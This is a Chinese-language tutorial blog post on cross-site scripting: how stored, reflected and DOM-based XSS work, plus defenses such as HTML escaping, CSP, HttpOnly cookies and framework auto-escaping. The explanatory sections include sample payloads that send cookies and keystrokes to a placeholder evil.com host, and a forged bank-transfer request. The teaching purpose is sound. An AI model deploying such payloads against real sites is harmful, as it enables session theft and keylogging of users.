---
title: 'XSS 攻击原理与防御实战：从入门到精通'
description: '深入理解 XSS 攻击的原理、类型与防御方案，构建安全的前端应用。'
pubDate: '2024-02-05'
tags: ['安全']
---

> "alert(1)" — 这是什么？  
> 这是一个 XSS 攻击代码。  
> 如果你的网站被植入这段代码，用户访问时就会弹出 alert。

XSS（Cross-Site Scripting）是最常见的 Web 攻击之一。据统计，XSS 占所有 Web 漏洞的 **40% 以上**。

## 1. XSS 攻击原理

### 1.1 什么是 XSS？

XSS 的核心是**把恶意代码注入到网页中**：

```javascript
// 正常用户输入
用户输入: <script>alert('Hello')</script>
页面显示: alert('Hello')  // 执行了！

// 攻击者输入
攻击者: <img src=x onerror=alert(document.cookie)>
页面执行: 偷走用户的 cookie！
```

### 1.2 攻击能做什么？

```javascript
// 1. 窃取 Cookie
document.location='http://evil.com/steal?c='+document.cookie

// 2. 监听键盘输入
document.onkeypress = function(e) {
  fetch('http://evil.com/log?key=' + e.key)
}

// 3. 修改页面内容
document.body.innerHTML = '<h1>你的网站已被黑</h1>'

// 4. 发起 CSRF 攻击
fetch('http://bank.com/transfer?to=hacker&amount=10000')
```

---

## 2. XSS 的三种类型

### 2.1 存储型 XSS（Stored XSS）

**最危险**：恶意代码存在数据库里，所有访问者都会中招。

```javascript
// 攻击者在评论区发表
评论内容: <script>fetch('http://evil.com?cookie='+document.cookie)</script>

// 数据库存储了这段代码
// 任何用户查看这条评论都会执行！
```

### 2.2 反射型 XSS（Reflected XSS）

恶意代码在 URL 参数里，服务器直接返回：

```url
http://example.com/search?q=<script>alert(1)</script>

// 服务器返回
<h1>搜索结果: <script>alert(1)</script></h1>
```

### 2.3 DOM 型 XSS（DOM-based XSS）

不经过服务器，完全在浏览器端：

```javascript
// URL: http://example.com/#name=<img src=x onerror=alert(1)>

// 前端代码
const hash = window.location.hash;
document.write('欢迎 ' + hash); // 直接把 hash 写入页面

// 浏览器执行
欢迎 <img src=x onerror=alert(1)>
```

---

## 3. 防御方案

### 3.1 转义（Escaping）

**最基本**的防御：

```javascript
// 前端转义
function escapeHTML(str) {
  return str
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#039;');
}

// 使用
document.getElementById('app').textContent = escapeHTML(userInput);
// 而不是
// document.getElementById('app').innerHTML = userInput;
```

### 3.2 内容安全策略（CSP）

```html
<!-- HTTP 头设置 -->
Content-Security-Policy: 
  script-src 'self' https://trusted.cdn.com;
  style-src 'self' 'unsafe-inline';
  img-src *;
  connect-src https://api.example.com;
```

```javascript
// meta 标签设置
<meta http-equiv="Content-Security-Policy" 
      content="script-src 'self'">
```

### 3.3 HTTPOnly Cookie

```javascript
// 服务器设置 Cookie
res.cookie('session', token, {
  httpOnly: true,  // JS 无法读取
  secure: true,
  sameSite: 'strict'
});

// 攻击者的 JS 无法获取
document.cookie  // 看不到 httpOnly 的 cookie
```

### 4. 使用现代框架

```jsx
// React: 自动转义
function App({ userInput }) {
  // ✅ 安全 - React 默认转义
  return <div>{userInput}</div>;
  
  // ❌ 危险 - 使用 dangerouslySetInnerHTML
  return <div dangerouslySetInnerHTML={{__html: userInput}} />;
}

// Vue: 同理
<template>
  <!-- ✅ 安全 -->
  {{ userInput }}
  
  <!-- ❌ 危险 -->
  <div v-html="userInput"></div>
</template>
```

---

## 4. 我的几点思考

1. **永远不要信任用户输入** — 即使是管理员输入的，也要转义

2. **Frontend 防御不够** — 后端也要做转义，防御是纵深的

3. **CSP 是大势所趋** — 虽然配置麻烦，但能防御 90% 的 XSS

4. **HTTPOnly 很重要** — 防止 Cookie 被偷，但前后端分离时 access token 没法用 HTTPOnly

5. **安全测试要做** — 用 Burp Suite、OWASP ZAP 定期扫描

---

## 总结

1. **XSS 本质** — 把恶意代码注入到页面
2. **三种类型** — 存储型、反射型、DOM 型
3. **防御方法** — 转义、CSP、HTTPOnly、现代框架
4. **防御原则** — 纵深防御，永远不相信用户输入

> 你的网站安全吗？用 `<script>alert(1)</script>` 测试一下。

---

**扩展阅读**：
- OWASP XSS Cheat Sheet
- CSP 详细配置指南

有问题评论区见 👍